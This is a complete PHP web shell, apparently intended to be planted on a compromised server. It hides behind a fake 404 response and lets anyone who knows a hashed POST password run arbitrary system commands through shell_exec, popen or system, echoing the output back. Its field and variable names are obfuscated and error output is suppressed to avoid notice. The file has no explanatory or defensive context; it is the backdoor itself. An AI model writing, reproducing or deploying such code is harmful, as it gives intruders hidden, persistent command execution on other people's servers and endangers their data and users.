<?php
@error_reporting(0);
@ini_set('display_errors', 0);


$y9lkYY1 = base64_decode("MTc5YWQ0NWM2Y2UyY2I5N2NmMTAyOWUyMTIwNDZlODE=");
if (!isset($_POST['cnCUTlSMtM']) || md5($_POST['cnCUTlSMtM']) !== $y9lkYY1) {
    http_response_code(404);
    die();
}

if (isset($_POST['_f0ye64fn'])) {
    if (function_exists('shell_exec')) { $dJXNtsPoTm = shell_exec($_POST['_f0ye64fn']); }
    else if (function_exists('popen')) { ob_start(); popen($_POST['_f0ye64fn']); $dJXNtsPoTm = ob_get_clean(); }
    else if (function_exists('system')) { ob_start(); system($_POST['_f0ye64fn']); $dJXNtsPoTm = ob_get_clean(); }
    echo $dJXNtsPoTm;
}

?>